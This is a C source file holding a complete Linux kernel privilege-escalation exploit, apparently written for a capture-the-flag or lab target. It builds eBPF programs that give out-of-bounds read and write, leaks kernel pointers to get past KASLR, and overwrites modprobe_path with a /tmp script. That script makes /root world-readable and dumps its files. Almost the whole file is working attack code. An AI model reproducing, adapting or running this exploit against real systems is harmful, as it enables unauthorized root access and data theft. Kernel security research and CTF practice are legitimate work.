#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

/* Helper: check if pointer looks like kernel heap (direct map) */
int is_heap_ptr(uint64_t v) {
    /* Kernel heap/direct map: 0xffff800000000000 - 0xffffc00000000000 */
    /* Check high 16 bits are 0xffff and bit 47 is set (canonical kernel) */
    /* and bits 46-44 are 8-b (direct map range) */
    if ((v >> 48) != 0xffff) return 0;
    uint64_t mid = (v >> 44) & 0xf;
    return (mid >= 0x8 && mid <= 0xb);
}

/* From vmlinux analysis */
#define MODPROBE_PATH_OFF 0x10be1e0

int main() {
    setbuf(stdout, NULL);
    printf("=== PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    /* Setup trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("echo 'chmod 777 /tmp/*' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scan\n");

    uint64_t ops = 0;
    uint64_t heap = 0;

    /* Scan for pointers */
    for (int64_t off = -0x300; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;

        /* ops pointer: in .rodata (0xffffffff8.c...... range with KASLR) */
        uint32_t hi = v >> 32;
        if (hi == 0xffffffff && ops == 0) {
            uint32_t lo_hi = (v >> 20) & 0xfff;
            if (lo_hi >= 0x81c && lo_hi <= 0xbff) {
                ops = v;
                printf("[+] ops@%ld: 0x%lx\n", off, v);
            }
        }

        /* heap pointer */
        if (is_heap_ptr(v) && heap == 0) {
            heap = v;
            printf("[+] heap@%ld: 0x%lx\n", off, v);
        }
    }

    if (!ops || !heap) {
        printf("[-] Missing: ops=%lx heap=%lx\n", ops, heap);
        return 1;
    }

    /* Calculate kernel base: ops is in .rodata at some offset from kbase
     * We don't know exact offset, but we can align to 2MB */
    uint64_t kbase = (ops & 0xffffffffffe00000ULL) - 0xc00000;
    printf("[*] kbase: 0x%lx\n", kbase);

    /* modprobe_path address */
    uint64_t mp_addr = kbase + MODPROBE_PATH_OFF;

    /* Our location is near the heap pointer (page-aligned) */
    uint64_t our_loc = heap & ~0xfffULL;
    printf("[*] our: 0x%lx\n", our_loc);

    /* Offset from our location to modprobe_path */
    int64_t mp_off = (int64_t)(mp_addr - our_loc);
    printf("[*] mp: 0x%lx, off: %ld\n", mp_addr, mp_off);

    /* Try to read and overwrite modprobe_path */
    uint64_t cur = arb_read(mp_off);
    char *c = (char*)&cur;
    printf("[*] cur: \"%.8s\"\n", c);

    if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
        printf("[+] Got it!\n");
        arb_write(mp_off, 0x0000782f706d742fULL); /* /tmp/x */
        system("/tmp/pwn 2>/dev/null");
        sleep(1);
        system("cat /tmp/f 2>/dev/null");
        system("cat /root/* 2>/dev/null");
    } else {
        /* Try different offsets */
        printf("[*] Trying offsets...\n");
        for (int64_t delta = -0x800000; delta <= 0x800000; delta += 0x200000) {
            int64_t try_off = mp_off + delta;
            cur = arb_read(try_off);
            c = (char*)&cur;
            if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                printf("[+] Found at delta %ld: \"%.8s\"\n", delta, c);
                arb_write(try_off, 0x0000782f706d742fULL);
                system("/tmp/pwn 2>/dev/null");
                sleep(1);
                system("cat /tmp/f 2>/dev/null");
                break;
            }
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'Nope'");
    close(mfd);
    return 0;
}
